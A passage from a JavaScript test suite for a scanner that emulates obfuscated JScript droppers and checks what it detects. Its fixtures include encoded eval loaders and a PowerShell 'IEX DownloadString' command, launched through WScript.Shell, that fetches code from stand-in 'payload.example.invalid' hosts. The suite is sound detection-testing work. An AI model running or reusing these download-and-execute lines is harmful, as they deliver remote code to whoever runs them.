const STATUS = 'if (x.status == 200) { ' + MARK_CODES + ' }';
const FSO = 'var fso = new ActiveXObject("Scripting.FileSystemObject");\n';
const B64 = (s) => Buffer.from(s, 'latin1').toString('base64');

const LOSS_SHAPES = [
  // (A callback handed to a call the model does not follow: the table's
  // first call is in it.)
  ['m01 lazy table, first called in a callback', DEC + 'var t = function () { t = function () { return ' + MARK_HEX + '; }; return t(); };\nunknownSink(function () { t(); });\neval(dec(t()));'],
  ['m03 a callback writes another known string', DEC + 'var t = ' + MARK_HEX + ';\nunknownSink(function () { t = "00"; });\neval(dec(t));'],
  ['m04 a callback replaces the function with one that gives the same', DEC + 'var g = function () { return ' + MARK_HEX + '; };\nunknownSink(function () { g = function () { return ' + MARK_HEX + '; }; });\neval(dec(g()));'],
  ['k25 addEventListener', LAZY + 'document.addEventListener("DOMContentLoaded", function () { var ev = _t()[1]; });\neval(_d(0));'],
  ['k26 Promise.then', LAZY + 'Promise.resolve().then(function () { var ev = _t()[1]; });\neval(_d(0));'],
  ['k27 $(document).ready', LAZY + '$(document).ready(function () { var ev = _t()[1]; });\neval(_d(0));'],
  ['k28 no callback', LAZY + 'eval(_d(0));'],
  ['k29 a COM method not modelled', LAZY + 'var o = WScript.CreateObject("Some.Thing"); o.Each(function () { var ev = _t()[1]; });\neval(_d(0));'],
  ['t11 a callback handed in a long loop', 'var a = 0, b = ""; for (var i = 0; i < 200000; i++) { unknownSink(function () { a = a + 1; b = b + "x"; }); }\n' + MARK_CODES],
  // (A null the model holds wrongly.)
  ['n01 optional chaining', 'var p = null; p?.abort();\n' + MARK_CODES],
  ['n02 recursion past the depth cap', 'var o = null; function walk(d) { if (d > 0) walk(d - 1); else o = { z: 1 }; } walk(70); var a = o.z;\n' + MARK_CODES],
  ['n03 a property of new String', 'var s = new String("ab"); s.k = { z: 1 }; var a = s.k.z;\n' + MARK_CODES],
  ['o01 a base64 table and ?.', '(function () {\n  var t = ' + JSON.stringify(MARK.match(/.{1,12}/g).map(B64)) + ';\n  var d = function (i) { return decodeURIComponent(escape(atob(t[i]))); };\n  var prev = null;\n'
    + '  function go() { prev?.abort(); var c = ""; for (var i = 0; i < t.length; i++) c += d(i); prev = { abort: function () {} }; eval(c); }\n  go();\n})();'],
  ['f1a arguments.callee', 'function f() { return arguments.callee.length; } f();\n' + MARK_CODES],
  ['f1b RegExp.$1', '/(a)/.test("a"); var c = RegExp.$1.length;\n' + MARK_CODES],
  ['f1c Number.MAX_VALUE', 'var m = Number.MAX_VALUE.toString();\n' + MARK_CODES],
  // (A host object's or a file's state taken for certain.)
  ['h01 with on a stream', 'var s = new ActiveXObject("ADODB.Stream");\n' + REQ_OPEN + 'x.send(); s.Open(); with (s) { Type = 1; } s.Write(x.responseBody);\n' + MARK_CODES],
  ['h02 a file deleted through another text', FSO + 'var P = "C:\\\\t\\\\a.txt"; fso.CreateTextFile(P, true).Close(); fso.DeleteFile("C:\\\\t\\\\x\\\\..\\\\a.txt"); fso.CreateTextFile(P, false).Close();\n' + MARK_CODES],
  ['h03 the current folder changed', FSO + 'var sh = new ActiveXObject("WScript.Shell"); fso.CreateTextFile("a.txt", true).Close(); sh.CurrentDirectory = "C:\\\\u"; fso.CreateTextFile("a.txt", false).Close();\n' + MARK_CODES],
  ['h04 a folder copied over, read past its end', FSO + 'var P = "C:\\\\t\\\\a.txt"; var a = fso.CreateTextFile(P, true); a.WriteLine("1"); a.Close(); fso.CopyFolder("C:\\\\v", "C:\\\\t", true); var r = fso.OpenTextFile(P, 1); r.ReadLine(); r.ReadLine();\n' + MARK_CODES],
  ['fe status after a send not followed', REQ_OPEN + 'var m = WScript.Arguments.length ? "send" : "abort"; x[m]();\n' + STATUS],
  ['s02 a key not known', REQ_OPEN + 'var o = { r: x }; o[WScript.Arguments(0)].send();\n' + STATUS],
  ['s03 a function not known', REQ_OPEN + 'Helper.go(x);\n' + STATUS],
  ['s04 code not known', REQ_OPEN + 'eval(WScript.Arguments(0));\n' + STATUS],
  ['s05 an index not known', REQ_OPEN + 'var a = [x]; a[WScript.Arguments.length].send();\n' + STATUS],
  ['s10 send in a try', REQ_OPEN + 'try { x.send(); } catch (e) {}\n' + STATUS],
  ['s11 a callback in a branch', REQ_OPEN + 'var cb = WScript.Arguments.length ? function () { x.send(); } : null; if (cb) cb();\n' + STATUS],
  ['s12 a loop that may not run', REQ_OPEN + 'for (var i = 0; i < WScript.Arguments.length; i++) x.send();\n' + STATUS],
  ['s13 opened again after the send', REQ_OPEN + 'x.send(); x.open("GET", "http://b.example.invalid/y", false);\n' + STATUS],
  ['s15 a string timer', REQ_OPEN + 'setTimeout("x.send()", 0); WScript.Sleep(100);\n' + STATUS],
  ['s16 new Function', REQ_OPEN + 'new Function("r", "r.send()")(x);\n' + STATUS],
  ['s17 a method of an object not known', REQ_OPEN + 'var o = Helper.make(); o.run(x);\n' + STATUS],
  ['s19 a prototype', REQ_OPEN + 'var P = { s: function () { this.r.send(); } }; var q = Object.create(P); q.r = x; q.s();\n' + STATUS],
  ['s20 apply', REQ_OPEN + 'var fn = function () { this.send(); }; fn.apply(x);\n' + STATUS],
  // (WScript.Quit, a certain end of the engine's: the evaluation goes on.)
  ['WScript.Quit', 'WScript.Quit(0);\n' + MARK_CODES],
  // (A handler the host calls: what it writes is not kept, `hostCalls`.)
  ['a flag an asynchronous request\'s handler sets, after a wait', 'var done = false; var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://a.example.invalid/", true); x.onreadystatechange = function () { done = true; }; x.send(); WScript.Sleep(100);\nif (!done) ' + MARK_CODES],
  ['a flag a synchronous request\'s handler sets', 'var done = false; var x = new ActiveXObject("MSXML2.XMLHTTP"); x.onreadystatechange = function () { done = true; }; x.open("GET", "http://a.example.invalid/", false); x.send();\nif (!done) ' + MARK_CODES],
  ['a table a handler reads, filled after the send', 'var x = new ActiveXObject("MSXML2.XMLHTTP"); var tb = []; x.onreadystatechange = function () { if (tb.length) eval(tb[0]); }; x.open("GET", "http://a.example.invalid/", false); x.send();\ntb.push(' + MARK_CODES.slice(5, -2) + ');'],
  ['a table a handler reads, filled after the wait', 'var x = new ActiveXObject("MSXML2.XMLHTTP"); var tb = []; function h() { if (tb.length) eval(tb[0]); } x.onreadystatechange = h; x.open("GET", "http://a.example.invalid/", true); x.send(); WScript.Sleep(1);\ntb.push(' + MARK_CODES.slice(5, -2) + ');'],
  ['a flag a handler sets, polled in a loop with a wait', 'var x = new ActiveXObject("MSXML2.XMLHTTP"); var done = null; x.onreadystatechange = function () { if (x.readyState == 4) done = "y"; }; x.open("GET", "http://a.example.invalid/x", true); x.send();\nwhile (done === null) WScript.Sleep(100);\nvar n = done.length;\n' + MARK_CODES],
  // (A stream never opened: as without the model, it holds what is
  // written to it.)
  ['a stream written and read without Open', 'var d = new ActiveXObject("Msxml2.DOMDocument"); var e = d.createElement("t"); e.dataType = "bin.base64"; e.text = "' + B64(MARK) + '";\n'
    + 'var s = new ActiveXObject("ADODB.Stream"); s.Type = 1; s.Write(e.nodeTypedValue); s.Position = 0; s.Type = 2; s.Charset = "us-ascii"; eval(s.ReadText());'],
  // (A host call that may throw, as one the model does not have may: its
  // `catch` runs.)
  ['the catch of a request opened', 'var x = new ActiveXObject("MSXML2.XMLHTTP"); try { x.open("GET", "http://a.example.invalid/", false); } catch (e) { ' + MARK_CODES + ' }'],
  ['the catch of a wait', 'try { WScript.Sleep(100); } catch (e) { ' + MARK_CODES + ' }'],
];

// Shapes on which something the host model has decided a course the first
// evaluation does not take, and the layer on the course it left was lost:
// a value the model answers with (what a file the script wrote holds, what
// `Run` or `Echo` return, an object where there was none, a member read
// in another case, a path built of literals), a handler the model calls
// (the functions it calls, one that sends again, one at each of many
// sends), a call the model takes not to throw, `typeof` of a global the
// model lacks. Each written with the marker payload.
const HOST2 = 'var fso = new ActiveXObject("Scripting.FileSystemObject"), sh = new ActiveXObject("WScript.Shell");\n';
const XOR_KEYED = JSON.stringify(Array.from(MARK).map((c, k) => String.fromCharCode(c.charCodeAt(0) ^ 'undefined'.charCodeAt(k % 9))).join(''));
const HOST_SHAPES = [
  ['x-d01 AtEndOfStream of a file the script wrote', HOST2 + 'var p = "C:\\\\t\\\\v.txt"; var f = fso.CreateTextFile(p, true); f.Close();\nif (!fso.OpenTextFile(p, 1).AtEndOfStream) ' + MARK_CODES],
  ['x-d04 ReadLine of a file another program rewrote', HOST2 + 'var p = "C:\\\\t\\\\v.txt"; var f = fso.CreateTextFile(p, true); f.WriteLine("1"); f.Close();\nsh.Run("cmd /c echo 2> C:\\\\t\\\\v.txt", 0, true);\nif (fso.OpenTextFile(p, 1).ReadLine() == "2") ' + MARK_CODES],
  ['x-d10 the length of the script\'s own text', HOST2 + 'if (fso.OpenTextFile(WScript.ScriptFullName, 1).ReadAll().length > 99999) ' + MARK_CODES],
  ['x-a01 what Run returns', HOST2 + 'if (sh.Run("cmd /c ping -n 1 a.example.invalid", 0) != 0) ' + MARK_CODES],
  ['x-b01 what Echo returns', 'if (WScript.Echo("x") !== undefined) ' + MARK_CODES],
  ['x-c01 the object Exec gives', 'var sh = new ActiveXObject("WScript.Shell"); var e = sh.Exec("cmd /c ver"); if (!e) ' + MARK_CODES],
  ['x-e01 a member read in another case', 'var sh = new ActiveXObject("WScript.Shell"); sh.Mode = 1; if (sh.mode != 1) ' + MARK_CODES],
  ['x-f01 BuildPath of literals', 'var fso = new ActiveXObject("Scripting.FileSystemObject"); if (fso.BuildPath("C:\\\\t", "a") != "C:\\\\t\\\\a") ' + MARK_CODES],
  ['x-h1 a function the handler calls, keyed after the send', DEC + 'function g() { eval(dec(KEY)); }\nvar done = false; var x = new ActiveXObject("MSXML2.XMLHTTP");\nx.onreadystatechange = function () { if (!done) g(); };\n'
    + 'x.open("GET", "http://a.example.invalid/", false); x.send();\ndone = true; var KEY = ' + MARK_HEX + ';'],
  ['x-h2 a handler that sends again, twice', 'var x = new ActiveXObject("MSXML2.XMLHTTP");\nx.onreadystatechange = function () { x.open("GET", "http://a.example.invalid/", false); x.send(); x.open("GET", "http://a.example.invalid/", false); x.send(); };\n'
    + 'x.open("GET", "http://a.example.invalid/", false); x.send();\n' + MARK_CODES],
  ['x-h3 a handler that retries', 'var x = new ActiveXObject("MSXML2.XMLHTTP");\nx.onreadystatechange = function () { if (x.status != 200) { x.open("GET", "http://a.example.invalid/1", false); x.send(); } };\n'
    + 'x.open("GET", "http://c.example.invalid/0", false); x.send();\n' + MARK_CODES],
  ['u1 a handler with a loop, at each of 2,000 sends', 'for (var i = 0; i < 2000; i++) { var x = new ActiveXObject("MSXML2.XMLHTTP"); x.onreadystatechange = function () { for (var j = 0; j < 1000; j++); }; x.open("GET", "http://h.example.invalid/p", false); x.send(); }\n' + MARK_CODES],
  ['x-t01 open in lower case, in a try', 'var s = new ActiveXObject("ADODB.Stream"); try { s.open(); } catch (e) { ' + MARK_CODES + ' }'],
  ['x-t04 CreateObject of a name not known, in a try', 'var k = WScript.Arguments(0); try { var o = WScript.CreateObject(k); } catch (e) { ' + MARK_CODES + ' }'],
  ['x-t06 savetofile in lower case, in a try', 'var s = new ActiveXObject("ADODB.Stream"); s.Open(); try { s.savetofile("C:\\\\t\\\\a.bin", 2); } catch (e) { ' + MARK_CODES + ' }'],
  ['g typeof JSON as the key', 'function d(s, k) { var o = ""; for (var i = 0; i < s.length; i++) o += String.fromCharCode(s.charCodeAt(i) ^ k.charCodeAt(i % k.length)); return o; }\neval(d(' + XOR_KEYED + ', typeof JSON));'],
];

// The first evaluation alone (`model: false`) holds none of the host
// model: it is the evaluator as it is without it, and its result is the
// run's text, layers, resolved strings, stop and counts. The host model's
// evaluation runs after it and only adds: what the script reaches and
// needs, and a layer only it found, after the first's.
test('two evaluations: each shape has its layer and its finding without the model, and the result with the model has all of the result without', async () => {
  // (On steps alone, the clock taken out: a slow machine does not stop
  // one run and not the other.)
  const LONG = { ms: 60000 };
  for (const [name, src] of HOST_SHAPES.concat(LOSS_SHAPES)) {
    const first = run(src, { model: false, budget: LONG }), both = run(src, { budget: LONG });
    const off = first.r, on = both.r;
    // (And the file's budget after both evaluations is what the first
    // alone leaves.)
    assert.deepEqual(left(both.b), left(first.b), name);
    assert.deepEqual(Object.keys(off).sort(), ['computedKeys', 'counts', 'layers', 'resolved', 'stopped', 'text'], name);
    assert.ok(off.layers.some(l => l.code === MARK), name);
    assert.equal(on.text, off.text, name);
    assert.equal(on.stopped, off.stopped, name);
    assert.equal(on.computedKeys, off.computedKeys, name);
    assert.deepEqual(on.counts, off.counts, name);
    assert.deepEqual(on.layers.slice(0, off.layers.length), off.layers, name);
    assert.deepEqual(on.resolved.slice(0, off.resolved.length), off.resolved, name);
    // (The finding: the layer run as code, critical. Not asked of a
    // shape whose first evaluation runs a loop to the end of its steps:
    // the scan has the file's two seconds, and a slow machine may not
    // get there.)
    if (first.b.steps > 1000000) continue;
    const encs = [];
    const walk = (fs) => { for (const f of fs || []) { if (!f) continue; encs.push(f.encoding + ':' + f.severity); walk(f.innerFindings); } };
    walk(await scan(src));
    assert.ok(encs.includes('JScript eval:critical'), name + ' ' + encs.join(','));
  }
});

test('two evaluations: the second runs on an allowance of its own, leaves the file\'s budget as the first left it, and says when it did not run or ended early', () => {
  const src = HOST2 + 'var p = fso.BuildPath("C:\\\\t", "a.txt"); WScript.Echo(p);\n' + XHR + 'eval(x.responseText);';
  const LONG = { ms: 60000 };
  const off = run(src, { model: false, budget: LONG }), on = run(src, { budget: LONG });
  // The rewrite is the first's: a path only the model knows stays as
  // written. The statement is the second's.
  assert.equal(on.r.text, off.r.text);
  assert.match(on.r.text, /WScript\.Echo\(p\)/);
  assert.deepEqual(on.said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)']);
  assert.deepEqual(off.said, []);
  assert.equal(on.r.model.ran, true);
  assert.equal(on.r.model.stopped, null);
  // Nothing the second spent is the file's: its steps, its memory, a
  // stop, the rewrite's allowance. What it spent is off its allowance.
  assert.deepEqual(left(on.b), left(off.b));
  assert.ok(on.b.model.steps < 5000000 && on.b.model.steps > 0, String(on.b.model.steps));
  assert.equal(off.b.model.steps, 5000000);
  // (The file's deadline moved by the time it took, and by no more.)
  assert.ok(on.b.away >= 0 && on.b.away < 60000, String(on.b.away));
  assert.ok(Math.abs(on.b.model.ms - (60000 - on.b.away)) < 0.001);
  // Nothing of the host model met: the second does not run, and spends
  // nothing.
  const quiet = 'var a = "ht" + "tp://marker.example.invalid/"; document.title = a; var e = eval("1 + 1");';
  const q = run(quiet, { budget: LONG }), q0 = run(quiet, { model: false, budget: LONG });
  assert.equal(q.r.model.skipped, true);
  assert.equal(q.r.model.ran, false);
  assert.deepEqual(left(q.b), left(q0.b));
  assert.equal(q.b.model.steps, 5000000);
  assert.deepEqual(q.r.layers, q0.r.layers);
  // `eval` read as a value is the second's to run: it runs, and adds the
  // layer after the first's.
  for (const t of ['var e = (0, eval)("var u = 1;");', 'var f = eval; f("var u = 1;");', 'var k = "ev"; this[k + "al"]("var u = 1;");']) {
    const v = run(t, { budget: LONG }), v0 = run(t, { model: false, budget: LONG });
    assert.equal(v.r.model.ran, true, t);
    assert.deepEqual(v0.r.layers, [], t);
    assert.deepEqual(v.r.layers.map(l => l.code), ['var u = 1;'], t);
    assert.equal(v.r.text, v0.r.text, t);
    // (A layer only the second found is written back on what the second
    // left of its own budget: the file's rewrite allowance is the
    // first's.)
    assert.deepEqual(left(v.b), left(v0.b), t);
  }
  // A page's `onload` handler is the model's too.
  assert.equal(run('function go() { var a = 1; } window.onload = go;', { page: true }).r.model.ran, true);
  assert.equal(run('function go() { var a = 1; } window.onload = go;').r.model.skipped, true);
  // A few steps of the allowance left: the second ends early and says
  // so; the first's result stands, and so does the file's budget.
  const tight = run(src, { budget: LONG, allowance: { steps: 60, ms: 60000 } });
  assert.equal(tight.r.stopped, null);
  assert.equal(tight.r.text, off.r.text);
  assert.deepEqual(tight.r.layers, off.r.layers);
  assert.match(String(tight.r.model.stopped), /step budget of 60 spent/);
  assert.deepEqual(tight.said, []);
  assert.deepEqual(left(tight.b), left(off.b));
  // A script run on a quarter of the file's budget: a quarter of what
  // the allowance has left.
  assert.match(String(run(src, { budget: LONG, allowance: { steps: 240, ms: 60000 }, quarter: true }).r.model.stopped), /step budget of 60 spent/);
  // Through the finder, a script over the size that runs on a quarter of
  // the file's budget: the second has a quarter of the allowance, and
  // what the finder gives back of the file's budget is whole again, its
  // deadline moved by the time the second took and by no more.
  const large = Array.from({ length: 7000 }, (_, i) => 'var v' + i + ' = ' + i + ';').join('\n') + '\n' + src;
  assert.ok(SE.codeSize(large, 'js').code > SE.LARGE);
  for (const [steps, want] of [[5000000, null], [4000, /^not run: step budget of 1,000 spent/]]) {
    const dq = new L.EncodedContentDetector(), bq = SE.makeBudget({ ms: 60000 });
    bq.model = { steps, ms: 60000 };
    dq._ownScriptEvalBudget = bq;
    const dl = bq.deadline;
    const cq = dq._findJScriptObfuscationCandidates(large, { formatTag: 'js' });
    assert.equal(cq.length, 1);
    if (want) assert.match(String(cq[0].model.stopped), want); else { assert.equal(cq[0].model.ran, true); assert.equal(cq[0].model.stopped, null); }
    assert.equal(bq.maxSteps, 5000000);
    assert.equal(bq.spent, null);
    assert.ok(Math.abs(bq.deadline - bq.away - dl) < 0.001, bq.deadline + ' ' + bq.away + ' ' + dl);
    // (A quarter at most, and one charge past it: reading the text is one.)
    assert.ok(bq.model.steps >= steps - Math.floor(steps / 4) - Math.ceil(large.length / 64) - 1024, String(bq.model.steps));
  }
  // The first spends the file's budget: the second still runs, on its
  // own, and the file's budget stays spent as the first left it.
  const long = HOST2 + 'var q = 0; for (var i = 0; i < 2000; i++) q += i;\n' + XHR + 'eval(x.responseText);';
  const half = { maxSteps: Math.floor(run(long, { model: false, budget: LONG }).b.steps / 2), ms: 60000 };
  const spent = run(long, { budget: half }), spent0 = run(long, { model: false, budget: half });
  assert.match(String(spent.r.stopped), /step budget/);
  assert.equal(spent.r.model.ran, true);
  assert.equal(spent.r.model.stopped, null);
  assert.equal(spent.said.length, 1);
  assert.equal(spent.b.kind, 'steps');
  assert.deepEqual(left(spent.b), left(spent0.b));
  // The allowance is spent: the second does not run, and says so.
  const none = run(src, { budget: LONG, allowance: { steps: 0, ms: 60000 } });
  assert.equal(none.r.stopped, null);
  assert.equal(none.r.model.ran, false);
  assert.match(none.r.model.stopped, /^not run: the allowance of the file's second evaluations is spent/);
  assert.deepEqual(left(none.b), left(off.b));
  assert.equal(run(src, { budget: LONG, allowance: { steps: 5000000, ms: 0 } }).r.model.ran, false);
  // The memory the second may hold is what the file's cap has left: the
  // two never hold more than the cap together.
  const big = 'var sh = new ActiveXObject("WScript.Shell"); var s = "0123456789abcdef"; while (s.length < 524288) s += s; var a = []; for (var i = 0; i < 8; i++) a.push(s + i);\n' + XHR + 'eval(x.responseText);';
  const m0 = run(big, { model: false, budget: LONG });
  assert.ok(m0.b.mem > 4 * 1048576, String(m0.b.mem));
  const fits = run(big, { budget: LONG }), over = run(big, { budget: { ms: 60000, maxMem: Math.floor(m0.b.mem * 1.5) } });
  assert.equal(fits.r.model.stopped, null);
  assert.equal(over.r.stopped, null);
  assert.match(String(over.r.model.stopped), /memory budget/);
  assert.deepEqual(left(over.b), left(m0.b));
  assert.equal(over.b.spent, null);
  // Said in the report's Evaluation facts, with nothing else to list,
  // for a script with a dropper's shapes; a plain library is quiet.
  const d = new L.EncodedContentDetector();
  d._scriptEvalKeepBehaviour(Object.assign({ lang: 'js', hides: false }, tight.r), Object.assign([], { left: 0 }));
  assert.ok(!d._scriptEvalBudget().behaviours);
  const cand = Object.assign({ lang: 'js', hides: true }, tight.r);
  d._scriptEvalKeepBehaviour(cand, Object.assign([], { left: 0 }));
  const kept = d._scriptEvalBudget().behaviours;
  assert.equal(kept.length, 1);
  assert.match(kept[0].evaluation.stopped, /step budget/);
  const RF = facts.loadModules(['src/constants.js', 'src/report-facts.js'], { expose: ['ReportFacts'] }).ReportFacts;
  const b0 = plain(d._scriptEvalBehaviour(Object.assign({ lang: 'js' }, none.r), Object.assign([], { left: 0 })));
  const g = Object.fromEntries(plain(RF.collect({ scriptBehaviour: [b0] }, {}).groups).map(x => [x.key, x]));
  assert.ok(g['script.evaluation'].pairs.some(([k, v]) => k === 'Stopped' && /^not run: the allowance/.test(v)), JSON.stringify(g['script.evaluation']));
  // And noted on the file, as a stop is, when the first evaluation went
  // to its end and the script has a dropper's shapes.
  const d2 = new L.EncodedContentDetector();
  d2._ownScriptEvalBudget = SE.makeBudget({ ms: 60000 });
  d2._ownScriptEvalBudget.model = { steps: 60, ms: 60000 };
  const c = d2._findJScriptObfuscationCandidates(src, { formatTag: 'js' });
  // (The candidate is kept for what its Evaluation facts say.)
  assert.ok(c.length && c[0].stopped === null && c[0].model && c[0].model.stopped, JSON.stringify(c.map(x => x.model)));
  const noted = plain(d2._ownScriptEvalBudget.notes || []);
  assert.ok(noted.some(n => /did not follow all this script does/.test(n.what) && /step budget/.test(n.why)), JSON.stringify(noted));
});

// A script that ends by starting PowerShell with a command line it
// built. Its second evaluation spends the whole allowance (callbacks
// asked what they give, each to the end of its steps): the cmd.exe and
// PowerShell evaluators that read the command line after it run on the
// file's budget as the first evaluation left it.
const LAUNCH = 'var c = "power" + "shell -nop -c \\"IEX ((New-Object Net.WebClient).DownloadString(\'http://pay\'+\'load.example.invalid/x\'))\\"";\nsh.Run(c);';
const SPENDS = 'var sh = new ActiveXObject("WScript.Shell");\n' + XHR + 'var t = x.responseText;\nfor (var i = 0; i < 400; i++) t.split("").map(function (c) { var k = 0; while (k < 100000) k++; return c.charCodeAt(0); });\n';
// A scan with the second evaluation as it is, or without it (`model:
// false` handed to every run): the findings by name and severity, the
// addresses, and what is left of the file's budget after all of it.
async function scanAs(src, model, tag) {
  const d = new L.EncodedContentDetector();
  const real = L.JsEval.run;
  const models = [];
  // (The first evaluation's result alone has no effects or needs: the
  // finder is handed them empty.)
  const bare = (r) => r.map(x => Object.assign({ effects: [], needs: [], worldMore: { effects: 0, needs: 0, files: 0 }, model: null }, x));
  L.JsEval.run = (s, b, p, o) => { const r = model ? real(s, b, p, o) : bare(real(s, b, p, Object.assign({}, o, { model: false }))); models.push(r[0].model || null); return r; };
  let list;
  try { list = await d.scan(src, new TextEncoder().encode(src), { fileType: tag || 'js', formatTag: tag || 'js' }); } finally { L.JsEval.run = real; }
  const encs = [], urls = [], rows = [];
  const walk = (fs) => { for (const f of fs || []) { if (!f) continue; encs.push(f.encoding + ':' + f.severity); for (const i of f.iocs || []) { if (i.type === PATTERN) rows.push(i.url); else urls.push(i.url); } walk(f.innerFindings); } };
  walk(list);
  const b = d._finderBudget.scriptEval;
  // (With what the file's layers have left of their room, and how many
  // of the file's notes are taken.)
  return { encs, urls, rows, models: plain(models), b, left: Object.assign(left(b), { layerRoom: b.layerRoom, notes: (b.notes || []).filter(n => !n.second).length }), notes: plain(b.notes || []) };
}

// The findings of `off` (name:severity) that `on` lacks: each needs one
// of its own in `on`, of that name, rated as high or higher.
function lacks(on, off) {
  const RANK = ['info', 'low', 'medium', 'high', 'critical'];
  const have = on.map(e => e.split(':'));
  const out = [];
  for (const e of off) {
    const [name, sev] = e.split(':');
    const i = have.findIndex(h => h && h[0] === name && RANK.indexOf(h[1]) >= RANK.indexOf(sev));
    if (i < 0) out.push(e); else have[i] = null;
  }
  return out;
}

test('two evaluations: a command line the script starts is read as without the second, which spent its allowance', async () => {
  const off = await scanAs(SPENDS + LAUNCH, false), on = await scanAs(SPENDS + LAUNCH, true);
  for (const v of [off, on]) {
    assert.ok(v.encs.includes('JScript deobfuscation:critical'), v.encs.join(','));
    assert.ok(v.encs.includes('cmd.exe deobfuscation:critical'), v.encs.join(','));
    assert.ok(v.encs.includes('cmd.exe powershell -Command:critical'), v.encs.join(','));
    assert.equal(v.urls.filter(u => u === 'http://payload.example.invalid/x').length, 3, v.urls.join(' '));
  }
  // The second ran, spent its allowance, and says so.
  assert.equal(on.models[0].ran, true);
  assert.match(String(on.models[0].stopped), /(?:step|time) budget/);
  assert.ok(on.notes.some(n => /did not follow all this script does/.test(n.what)), JSON.stringify(on.notes));
  // (A loop cut short ends the evaluation with its reserve of steps
  // unspent.)
  assert.ok(on.b.model.steps <= 500000 || on.b.model.ms < 1, JSON.stringify(on.b.model));
  // After the whole scan (the JScript, then the command line read by the
  // cmd.exe and PowerShell evaluators) the file's budget is the same.
  assert.deepEqual(on.left, off.left);
  // Every finding and address without the second is there with it.
  assert.deepEqual(lacks(on.encs, off.encs), []);
  assert.deepEqual(on.urls, off.urls);
});

test('two evaluations: the allowance is one for all the scripts of a file', async () => {
  const src = HOST2 + XHR + 'eval(x.responseText);';
  const A = 'the answer to GET http://dl.example.invalid/next is run as code (eval)';
  const LONG = { ms: 60000 };
  const cost = 5000000 - run(src, { budget: LONG }).b.model.steps;
  assert.ok(cost > 20, String(cost));
  // Three runs on one budget, with the allowance of one and a half: the
  // first has what it needs, the second what is left, the third nothing.
  const b = SE.makeBudget(LONG), b0 = SE.makeBudget(LONG);
  b.model = { steps: Math.floor(cost * 1.5), ms: 60000 };
  const three = [0, 1, 2].map(() => plain(L.JsEval.run([src], b, null, {})[0]));
  for (let i = 0; i < 3; i++) L.JsEval.run([src], b0, null, { model: false });
  assert.equal(three[0].model.stopped, null);
  assert.deepEqual(plain(SE.statements(three[0]).map(s => s.text)), [A]);
  assert.match(String(three[1].model.stopped), /step budget/);
  assert.equal(three[2].model.ran, false);
  assert.match(three[2].model.stopped, /^not run: the allowance/);
  assert.ok(b.model.steps < 1, String(b.model.steps));
  // And the file's budget is what three first evaluations leave.
  assert.deepEqual(left(b), left(b0));
  // Through the finder: a script, and a second one the file holds as
  // Base64, decoded and evaluated after it. The first's second
  // evaluation spends the allowance; the other's does not run, and its
  // command line is still read.
  const inner = SPENDS.replace(/dl\.example/, 'two.example') + LAUNCH.replace('load.example', 'load2.example');
  const file = SPENDS + LAUNCH + '\nvar next = "' + Buffer.from(inner).toString('base64') + '";\n';
  const off = await scanAs(file, false), on = await scanAs(file, true);
  assert.ok(off.models.length >= 2, String(off.models.length));
  assert.equal(on.models.length, off.models.length);
  assert.equal(on.models[0].ran, true);
  assert.match(String(on.models[0].stopped), /(?:step|time) budget/);
  // (What a loop cut short left of the allowance is the next one's, and
  // goes the same way.)
  for (const m of on.models.slice(1)) assert.ok(/^not run: the allowance/.test(String(m.stopped)) || /(?:step|time) budget/.test(String(m.stopped)), String(m.stopped));
  assert.ok(on.b.model.steps <= 500000 || on.b.model.ms < 1, JSON.stringify(on.b.model));
  for (const v of [off, on]) for (const u of ['http://payload.example.invalid/x', 'http://payload2.example.invalid/x']) assert.ok(new Set(v.urls).has(u), u + ' ' + v.urls.join(' '));
  assert.deepEqual(on.left, off.left);
  assert.deepEqual(lacks(on.encs, off.encs), []);
  assert.deepEqual(on.urls, off.urls);
});

test('two evaluations: a layer only the second found is a finding with what its text says, and is handed to no evaluator: what the file evaluates next has its budget', async () => {
  // A command line only the second evaluation knows whole (`BuildPath`
  // is the model's), run in an `eval`: a layer only the second found.
  // Its PowerShell would take the file's steps (an endless loop).
  const b64 = (t) => Buffer.from(t).toString('base64');
  const hidden = 'var fso = new ActiveXObject("Scripting.FileSystemObject"), sh = new ActiveXObject("WScript.Shell");\nvar k = fso.BuildPath("po", "wershell").replace("\\\\", "");\n'
    + 'eval("sh.Run(\'" + k + " -nop -c \\"while ($true) { $x = [char]65 }; iwr http://payload9.example.invalid/z\\"\')");\n';
  const r = run(hidden);
  assert.deepEqual(r.r.added, { layers: 1, resolved: 1 });
  assert.match(r.r.layers[r.r.layers.length - 1].code, /^sh\.Run\('powershell -nop -c "while/);
  assert.equal(run(hidden, { model: false }).r.layers.length, 0);
  // Two scripts the file holds as Base64: that one, then a dropper whose
  // command line the cmd.exe and PowerShell evaluators read.
  const next = 'var s = new ActiveXObject("WScript.Shell");\n' + LAUNCH.replace(/\bsh\b/g, 's');
  const file = 'var a = "' + b64(hidden) + '";\nvar b = "' + b64(next) + '";\n';
  const off = await scanAs(file, false), on = await scanAs(file, true);
  assert.ok(off.encs.includes('cmd.exe powershell -Command:critical'), off.encs.join(','));
  assert.ok(new Set(off.urls).has('http://payload.example.invalid/x'), off.urls.join(' '));
  // The layer is there, with the address its text holds, and nothing
  // under it: its command line was not evaluated.
  assert.ok(on.encs.includes('JScript eval:high'), on.encs.join(','));
  assert.ok(new Set(on.urls).has('http://payload9.example.invalid/z'), on.urls.join(' '));
  assert.equal(on.encs.filter(e => /^cmd\.exe powershell/.test(e)).length, off.encs.filter(e => /^cmd\.exe powershell/.test(e)).length);
  // The file's budget, its layers' room and its notes are as without
  // the second evaluation; every finding and address is there.
  assert.deepEqual(on.left, off.left);
  assert.deepEqual(lacks(on.encs, off.encs), []);
  for (const u of off.urls) assert.ok(new Set(on.urls).has(u), u);
  // A script the first evaluation's result would not have kept (nothing
  // rewritten, no layer: its command line is glued inside a loop) is
  // kept for what the second says it does. It is the second's alone:
  // its command line is handed to no evaluator either.
  const loopy = 'var sh = new ActiveXObject("WScript.Shell");\nfor (var i = 0; i < 2; i++) { sh.Run("power" + "shell -nop -c \\"while ($true) { $x = [char]65 }; iwr http://payload8.example.invalid/z\\""); }\n';
  const d0 = new L.EncodedContentDetector();
  d0._ownScriptEvalBudget = SE.makeBudget({ ms: 60000 });
  const c0 = d0._findJScriptObfuscationCandidates(loopy, { formatTag: 'js' });
  assert.equal(c0.length, 1);
  assert.equal(c0[0].own, true);
  assert.equal(c0[0].deobfuscated, loopy);
  assert.ok(c0[0].resolved.some(x => /^powershell -nop/.test(typeof x === 'string' ? x : x.v)), JSON.stringify(c0[0].resolved));
